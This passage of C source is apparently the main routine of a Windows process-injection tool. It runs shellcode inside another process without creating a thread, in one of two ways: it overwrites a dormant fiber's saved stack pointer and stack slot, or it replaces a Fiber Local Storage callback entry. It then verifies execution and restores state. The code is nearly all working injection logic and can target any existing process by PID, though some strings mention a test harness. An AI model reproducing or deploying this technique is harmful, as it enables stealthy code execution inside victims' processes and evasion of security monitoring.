               "slot (test harness only, not a generic real target)\n");
        Sleep(250);
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu%s; target must already have a fiber-using "
               "thread%s\n", (unsigned long)target_pid,
               target_tid ? " (thread filter active)" : "",
               inject_mode == INJECT_MODE_FLS ? " and FLS callback table" : " and dormant fibers");
    }

    /* 1. Open target process. */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu; needs "
                        "PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|"
                        "PROCESS_QUERY_INFORMATION|SYNCHRONIZE)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. Enumerate target threads using fibers (TEB HasFiberData + FiberData). */
    fiber_thread_count = enumerate_fiber_threads(h_proc, target_pid, target_tid,
                                                 &fiber_threads);
    if (fiber_thread_count == 0) {
        fprintf(stderr, "[-] precondition not met: no thread with HasFiberData set "
                        "and a valid TEB->NtTib.FiberData fiber object found in pid %lu%s\n",
                (unsigned long)target_pid,
                target_tid ? " for the requested --thread-id" : "");
        goto cleanup;
    }
    for (i = 0; i < fiber_thread_count; i++) {
        printf("[+] fiber thread tid=%lu teb=0x%llx current_fiber=0x%llx "
               "base_cookie=0x%llx\n",
               (unsigned long)fiber_threads[i].tid,
               (unsigned long long)fiber_threads[i].teb,
               (unsigned long long)fiber_threads[i].fiber_addr,
               (unsigned long long)fiber_threads[i].base_cookie);
    }
    selected_fiber_thread = 0;
    printf("[+] selected fiber thread tid=%lu current_fiber=0x%llx "
           "fls_data=0x%llx\n",
           (unsigned long)fiber_threads[selected_fiber_thread].tid,
           (unsigned long long)fiber_threads[selected_fiber_thread].fiber_addr,
           (unsigned long long)rd_u64(fiber_threads[selected_fiber_thread].fiber_raw +
                                      FIBER_OFF_FLS_DATA));

    if (inject_mode == INJECT_MODE_REDIRECT) {
        const FIBER_CANDIDATE *chosen;
        ULONG64 chosen_rsp = 0, chosen_cont = 0;
        BYTE fiber_raw[FIBER_OBJECT_SIZE];
        ULONG64 current_fiber_now = 0;
        ULONG64 continuation_now = 0;

        /* 3. Scan target NT heaps for 0x530-byte valid dormant fiber objects. */
        dormant_count = scan_dormant_fibers(
            h_proc, fiber_threads[selected_fiber_thread].base_cookie,
            fiber_threads, fiber_thread_count,
            &dormant, &blocks_scanned, &heaps_scanned, &segment_heaps);
        printf("[+] heap scan: %d NT heap(s), %d segment(s), %llu heap block(s) decoded, "
               "%d dormant fiber object(s)\n",
               heaps_scanned, segment_heaps,
               (unsigned long long)blocks_scanned, dormant_count);
        for (i = 0; i < dormant_count; i++) {
            printf("[+]   dormant fiber[%d] address=0x%llx Context.Rsp=0x%llx "
                   "Context.Rip=0x%llx\n",
                   i, (unsigned long long)dormant[i].addr,
                   (unsigned long long)rd_u64(dormant[i].raw + FIBER_OFF_CONTEXT_RSP),
                   (unsigned long long)rd_u64(dormant[i].raw + FIBER_OFF_CONTEXT_RIP));
        }
        if (dormant_count == 0) {
            fprintf(stderr, "[-] precondition not met: no valid dormant fiber object "
                            "found in target heaps (no 0x530-byte heap block with matching "
                            "XoredCookie/StackBase)\n");
            goto cleanup;
        }

        chosen = choose_dormant_fiber(h_proc, dormant, dormant_count,
                                      forced_fiber_addr);
        if (!chosen) {
            fprintf(stderr, "[-] no usable dormant fiber found%s\n",
                    forced_fiber_addr ? " at --fiber-address" : "");
            goto cleanup;
        }
        chosen_fiber_addr = chosen->addr;
        if (!validate_redirect_target(h_proc, chosen, &chosen_rsp, &chosen_cont)) {
            fprintf(stderr, "[-] chosen dormant fiber 0x%llx failed context validation\n",
                    (unsigned long long)chosen_fiber_addr);
            goto cleanup;
        }
        printf("[+] selected dormant fiber 0x%llx: Context.Rsp=0x%llx repl=[rsp]=0x%llx\n",
               (unsigned long long)chosen_fiber_addr,
               (unsigned long long)chosen_rsp,
               (unsigned long long)chosen_cont);

        /* 4. Stage wrapper stub + shellcode. */
        if (!stage_payload(h_proc, sc, sc_size, &exec_buf, &exec_size,
                           &marker_buf, &stub_addr, &shell_addr, &marker_addr,
                           &stub_len)) {
            goto cleanup;
        }

        /* Re-read the chosen dormant fiber just before patching to refresh its
         * Context.Rsp in case it switched in/out while we staged the payload. */
        if (!read_remote(h_proc, chosen_fiber_addr, fiber_raw, sizeof(fiber_raw)) ||
            !validate_fiber_raw(chosen_fiber_addr, fiber_raw,
                                fiber_threads[selected_fiber_thread].base_cookie,
                                NULL)) {
            fprintf(stderr, "[-] dormant fiber 0x%llx changed or disappeared before patch\n",
                    (unsigned long long)chosen_fiber_addr);
            goto cleanup;
        }
        orig_ctx_rsp = rd_u64(fiber_raw + FIBER_OFF_CONTEXT_RSP);
        if (!is_canonical_user_ptr(orig_ctx_rsp) ||
            !read_remote_u64(h_proc, orig_ctx_rsp, &continuation_now) ||
            !is_canonical_user_ptr(continuation_now)) {
            fprintf(stderr, "[-] dormant fiber 0x%llx has invalid Context.Rsp/continuation\n",
                    (unsigned long long)chosen_fiber_addr);
            goto cleanup;
        }
        if (!read_remote_u64(h_proc, fiber_threads[selected_fiber_thread].teb +
                             TEB_OFF_FIBER_DATA, &current_fiber_now)) {
            current_fiber_now = 0;
        }
        if (current_fiber_now == chosen_fiber_addr) {
            fprintf(stderr, "[-] selected fiber 0x%llx became the running fiber before patch; "
                            "retry injection when it is dormant\n",
                    (unsigned long long)chosen_fiber_addr);
            goto cleanup;
        }
        new_ctx_rsp = orig_ctx_rsp - 8;
        if (!region_is_writable(h_proc, new_ctx_rsp) ||
            !read_remote_u64(h_proc, new_ctx_rsp, &new_rsp_backup)) {
            fprintf(stderr, "[-] cannot read/write dormant fiber stack below Context.Rsp\n");
            goto cleanup;
        }

        /* 5. Poison dormant fiber stack + saved CONTEXT.Rsp. */
        {
            SIZE_T written = 0;
            if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)new_ctx_rsp,
                                    &stub_addr, sizeof(stub_addr), &written) ||
                written != sizeof(stub_addr)) {
                fprintf(stderr, "[-] WriteProcessMemory(fiber stack stub ptr) failed "
                                "(error %lu)\n", GetLastError());
                goto cleanup;
            }
            if (!WriteProcessMemory(h_proc,
                                    (LPVOID)(ULONG_PTR)(chosen_fiber_addr + FIBER_OFF_CONTEXT_RSP),
                                    &new_ctx_rsp, sizeof(new_ctx_rsp), &written) ||
                written != sizeof(new_ctx_rsp)) {
                fprintf(stderr, "[-] WriteProcessMemory(FiberContext.Rsp) failed "
                                "(error %lu)\n", GetLastError());
                goto cleanup;
            }
            redirect_applied = 1;
            printf("[+] poisoned dormant fiber 0x%llx: Context.Rsp 0x%llx -> 0x%llx, "
                   "wrote stub ptr 0x%llx at new RSP (original [rsp]=0x%llx)\n",
                   (unsigned long long)chosen_fiber_addr,
                   (unsigned long long)orig_ctx_rsp,
                   (unsigned long long)new_ctx_rsp,
                   (unsigned long long)stub_addr,
                   (unsigned long long)continuation_now);
            printf("[*] waiting up to %lu ms for the target to switch to the poisoned fiber\n",
                   (unsigned long)timeout_ms);
        }

        /* 6. Wait for execution. */
        if (result_check && strcmp(result_check, "exit_error") == 0) {
            wait_res = WaitForSingleObject(h_proc, timeout_ms);
            if (wait_res == WAIT_TIMEOUT) {
                fprintf(stderr, "[-] target did not switch to the poisoned fiber and run "
                                "exit_error within %lu ms\n", (unsigned long)timeout_ms);
                goto cleanup;
            }
            if (wait_res != WAIT_OBJECT_0) {
                fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                        (unsigned long)wait_res, GetLastError());
                goto cleanup;
            }
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited, exit code=%lu\n",
                   (unsigned long)process_code);
            if (process_code != 42) {
                fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                        (unsigned long)process_code);
                goto cleanup;
            }
            printf("[+] verified target terminated by shellcode executed from a "
                   "resumed fiber with exit code 42\n");
            marker_seen = 1;
        } else {
            int exited = 0;
            DWORD exit_code = 0;
            if (!wait_for_marker_or_exit(h_proc, marker_addr, timeout_ms,
                                         &exited, &exit_code)) {
                if (exited) {
                    process_exited = 1;
                    process_code = exit_code;
                    fprintf(stderr, "[-] target process exited before completion marker "
                                    "(exit code %lu)\n", (unsigned long)process_code);
                } else {
                    fprintf(stderr, "[-] dormant fiber was not resumed within %lu ms "
                                    "(target may not switch to that fiber); payload did "
                                    "not run\n", (unsigned long)timeout_ms);
                }
                goto cleanup;
            }
            marker_seen = 1;
            printf("[+] dormant fiber resumed: wrapper stub ran payload and wrote "
                   "completion marker 0x%08lx\n", (unsigned long)COMPLETION_MARKER);
            Sleep(SETTLE_MS);
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited after payload execution "
                                "(exit code %lu)\n", (unsigned long)process_code);
                goto cleanup;
            }
            if (!check_payload_side_effect(result_check, target_pid, timeout_ms, spawned)) {
                goto cleanup;
            }
            printf("[+] target process still running after fiber execution\n");
        }
        rc = 0;
    } else {
        /* FLS callback overwrite mode. */
        FLS_TABLE fls_table;
        const FLS_CALLBACK_ENTRY *selected_entry = NULL;
        ULONG64 fls_data_candidates[64];
        int fls_data_count = 0;
        ULONG64 main_base = 0, main_size = 0;
        BOOL have_table = FALSE;
        int idx;

        ZeroMemory(&fls_table, sizeof(fls_table));
        fls_data_candidates[fls_data_count++] =
            rd_u64(fiber_threads[selected_fiber_thread].fiber_raw + FIBER_OFF_FLS_DATA);
        {
            ULONG64 teb_fls = 0;
            if (read_remote_u64(h_proc,
                                fiber_threads[selected_fiber_thread].teb + TEB_OFF_FLS_DATA,
                                &teb_fls)) {
                fls_data_candidates[fls_data_count++] = teb_fls;
            }
        }

        for (idx = 0; idx < fls_data_count && !have_table; idx++) {
            ULONG64 fd = fls_data_candidates[idx];
            if (!fd) {
                continue;
            }
            if (find_fls_table_from_data(h_proc, fd, &fls_table)) {
                have_table = TRUE;
                printf("[+] FLS data 0x%llx -> GLOBAL_FLS_DATA 0x%llx\n",
                       (unsigned long long)fd,
                       (unsigned long long)fls_table.global_addr);
            }
        }

        if (!have_table) {
            /* Current fiber may not hold FLS data; scan dormant fibers for one. */
            printf("[*] current fiber/TEB has no resolvable FLS data; scanning dormant fibers\n");
            dormant_count = scan_dormant_fibers(
                h_proc, fiber_threads[selected_fiber_thread].base_cookie,
                fiber_threads, fiber_thread_count,
                &dormant, &blocks_scanned, &heaps_scanned, &segment_heaps);
            for (i = 0; i < dormant_count && !have_table; i++) {
                ULONG64 fd = rd_u64(dormant[i].raw + FIBER_OFF_FLS_DATA);
                if (fd && find_fls_table_from_data(h_proc, fd, &fls_table)) {
                    have_table = TRUE;
                    printf("[+] dormant fiber 0x%llx FLS data 0x%llx -> "
                           "GLOBAL_FLS_DATA 0x%llx\n",
                           (unsigned long long)dormant[i].addr,
                           (unsigned long long)fd,
                           (unsigned long long)fls_table.global_addr);
                }
            }
        }
        if (!have_table) {
            fprintf(stderr, "[-] precondition not met: no remote FLS data/callback table "
                            "found for pid %lu (target must use Fiber Local Storage)\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }

        get_main_module_range(target_pid, &main_base, &main_size);
        if (main_base) {
            printf("[*] target main module range: 0x%llx - 0x%llx\n",
                   (unsigned long long)main_base,
                   (unsigned long long)(main_base + main_size));
        }
        selected_entry = select_fls_entry(&fls_table, fls_index_opt, main_base, main_size);
        print_fls_entries(&fls_table, selected_entry);
        if (!selected_entry) {
            fprintf(stderr, "[-] no selectable FLS callback entry%s\n",
                    fls_index_opt >= 0 ? " at --fls-index" : " found in callback table");
            fls_table_free(&fls_table);
            goto cleanup;
        }
        fls_entry_addr = selected_entry->entry_addr;
        fls_orig_callback = selected_entry->callback;
        fls_selected_index = selected_entry->index;
        printf("[+] selected FLS index %lu at 0x%llx: original callback=0x%llx "
               "(%s)\n",
               (unsigned long)fls_selected_index,
               (unsigned long long)fls_entry_addr,
               (unsigned long long)fls_orig_callback,
               fls_orig_callback == 0xFFFFFFFFFFFFFFFFULL ? "NULL" : "function");
        fls_table_free(&fls_table);

        /* Stage wrapper stub + shellcode. */
        if (!stage_payload(h_proc, sc, sc_size, &exec_buf, &exec_size,
                           &marker_buf, &stub_addr, &shell_addr, &marker_addr,
                           &stub_len)) {
            goto cleanup;
        }

        /* Overwrite callback entry. */
        {
            SIZE_T written = 0;
            if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)fls_entry_addr,
                                    &stub_addr, sizeof(stub_addr), &written) ||
                written != sizeof(stub_addr)) {
                fprintf(stderr, "[-] WriteProcessMemory(FLS callback entry) failed "
                                "(error %lu)\n", GetLastError());
                goto cleanup;
            }
            fls_applied = 1;
            printf("[+] overwrote FLS callback[%lu] at 0x%llx with wrapper stub 0x%llx "
                   "(original 0x%llx)\n",
                   (unsigned long)fls_selected_index,
                   (unsigned long long)fls_entry_addr,
                   (unsigned long long)stub_addr,
                   (unsigned long long)fls_orig_callback);
            printf("[*] waiting up to %lu ms for FLS callback trigger (FlsFree / "
                   "DeleteFiber / thread exit)\n", (unsigned long)timeout_ms);
        }

        if (result_check && strcmp(result_check, "exit_error") == 0) {
            wait_res = WaitForSingleObject(h_proc, timeout_ms);
            if (wait_res == WAIT_TIMEOUT) {
                fprintf(stderr, "[-] FLS callback did not trigger exit_error within "
                                "%lu ms\n", (unsigned long)timeout_ms);
                goto cleanup;
            }
            if (wait_res != WAIT_OBJECT_0) {
                fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                        (unsigned long)wait_res, GetLastError());
                goto cleanup;
            }
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited, exit code=%lu\n",
                   (unsigned long)process_code);
            if (process_code != 42) {
                fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                        (unsigned long)process_code);
                goto cleanup;
            }
            printf("[+] verified target terminated by shellcode executed from an "
                   "FLS callback with exit code 42\n");
            marker_seen = 1;
        } else {
            int exited = 0;
            DWORD exit_code = 0;
            if (!wait_for_marker_or_exit(h_proc, marker_addr, timeout_ms,
                                         &exited, &exit_code)) {
                if (exited) {
                    process_exited = 1;
                    process_code = exit_code;
                    fprintf(stderr, "[-] target process exited before completion marker "
                                    "(exit code %lu)\n", (unsigned long)process_code);
                } else {
                    fprintf(stderr, "[-] FLS callback did not execute within %lu ms "
                                    "(target may not free the FLS index/delete the fiber "
                                    "or exit the thread)\n", (unsigned long)timeout_ms);
                }
                goto cleanup;
            }
            marker_seen = 1;
            printf("[+] FLS callback fired: wrapper stub ran payload and wrote "
                   "completion marker 0x%08lx\n", (unsigned long)COMPLETION_MARKER);
            Sleep(SETTLE_MS);
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited after payload execution "
                                "(exit code %lu)\n", (unsigned long)process_code);
                goto cleanup;
            }
            if (!check_payload_side_effect(result_check, target_pid, timeout_ms, spawned)) {
                goto cleanup;
            }
            printf("[+] target process still running after FLS callback execution\n");
        }
        rc = 0;
    }

cleanup:
    if (h_proc && !process_exited) {
        /* Restore FLS callback pointer if still pointing at our stub. */
        if (fls_applied && !fls_restored && fls_entry_addr) {
            ULONG64 cur_cb = 0;
            if (read_remote_u64(h_proc, fls_entry_addr, &cur_cb)) {
                if (cur_cb == stub_addr) {
                    SIZE_T written = 0;
                    if (WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)fls_entry_addr,
                                           &fls_orig_callback,
                                           sizeof(fls_orig_callback), &written) &&
                        written == sizeof(fls_orig_callback)) {
                        fls_restored = 1;
                        printf("[+] restored FLS callback entry at 0x%llx to 0x%llx\n",
                               (unsigned long long)fls_entry_addr,
                               (unsigned long long)fls_orig_callback);
                    } else {
                        fprintf(stderr, "[-] failed to restore FLS callback entry at "
                                        "0x%llx (error %lu)\n",
                                (unsigned long long)fls_entry_addr, GetLastError());
                    }
                } else {
                    printf("[*] FLS callback entry changed by target to 0x%llx; no restore needed\n",
                           (unsigned long long)cur_cb);
                }
            }
        }

        /* Restore redirect CONTEXT.Rsp only when it is still our pending value.
         * If the fiber already resumed and the stub ran, the field is stale and
         * will be overwritten on the next SwitchToFiber; restore it as well. */
        if (redirect_applied && !redirect_restored && chosen_fiber_addr) {
            ULONG64 cur_ctx_rsp = 0;
            if (read_remote_u64(h_proc, chosen_fiber_addr + FIBER_OFF_CONTEXT_RSP,
                                &cur_ctx_rsp) && cur_ctx_rsp == new_ctx_rsp) {
                SIZE_T written = 0;
                if (WriteProcessMemory(h_proc,
                                       (LPVOID)(ULONG_PTR)(chosen_fiber_addr + FIBER_OFF_CONTEXT_RSP),
                                       &orig_ctx_rsp, sizeof(orig_ctx_rsp), &written) &&
                    written == sizeof(orig_ctx_rsp)) {
                    redirect_restored = 1;
                    printf("[+] restored dormant fiber Context.Rsp 0x%llx -> 0x%llx\n",
                           (unsigned long long)new_ctx_rsp,
                           (unsigned long long)orig_ctx_rsp);
                } else {
                    fprintf(stderr, "[-] failed to restore FiberContext.Rsp (error %lu)\n",
                            GetLastError());
                }
            }
        }

        /* If a pending redirect was never consumed and has been restored, put
         * the original stack word back. If the stub already ran, do not touch
         * the live stack below RSP. */
        if (redirect_applied && !marker_seen && redirect_restored && chosen_fiber_addr) {
            ULONG64 cur_slot = 0;
            if (read_remote_u64(h_proc, new_ctx_rsp, &cur_slot) && cur_slot == stub_addr) {
                SIZE_T written = 0;
                if (WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)new_ctx_rsp,
                                       &new_rsp_backup, sizeof(new_rsp_backup), &written) &&
                    written == sizeof(new_rsp_backup)) {
                    printf("[+] restored dormant fiber stack slot at 0x%llx\n",
                           (unsigned long long)new_ctx_rsp);
                }
            }
        }

        /* Free staged buffers when execution is definitely complete, or when a
         * pending redirect/FLS trigger was restored and can no longer fire. */
        if (exec_buf || marker_buf) {
            int safe_to_free = 0;
            if (rc == 0 && (marker_seen || process_exited)) {
                safe_to_free = 1;
            } else if (!marker_seen && redirect_applied && redirect_restored &&
                       inject_mode == INJECT_MODE_REDIRECT) {
                ULONG64 cur_slot = 0;
                if (!read_remote_u64(h_proc, new_ctx_rsp, &cur_slot) || cur_slot != stub_addr) {
                    safe_to_free = 1;
                }
            } else if (!marker_seen && fls_applied && fls_restored &&
                       inject_mode == INJECT_MODE_FLS) {
                safe_to_free = 1;
            }
            if (safe_to_free) {
                if (exec_buf) {
                    if (!VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE)) {
                        fprintf(stderr, "[-] VirtualFreeEx(exec) failed (error %lu)\n",
                                GetLastError());
                    } else {
                        printf("[+] freed staged stub/shellcode buffer 0x%p\n", exec_buf);
                    }
                    exec_buf = NULL;
                }
                if (marker_buf) {
                    if (!VirtualFreeEx(h_proc, marker_buf, 0, MEM_RELEASE)) {
                        fprintf(stderr, "[-] VirtualFreeEx(marker) failed (error %lu)\n",
                                GetLastError());
                    } else {
                        printf("[+] freed marker buffer 0x%p\n", marker_buf);
                    }
                    marker_buf = NULL;
                }
            } else {
                fprintf(stderr, "[*] leaving staged buffers allocated (stub=0x%llx "
                                "marker=0x%llx) because a delayed trigger may still "
                                "reference them\n",
                        (unsigned long long)stub_addr,
                        (unsigned long long)marker_addr);
            }
        }
    }

    free(dormant);
    free(fiber_threads);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned) {
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
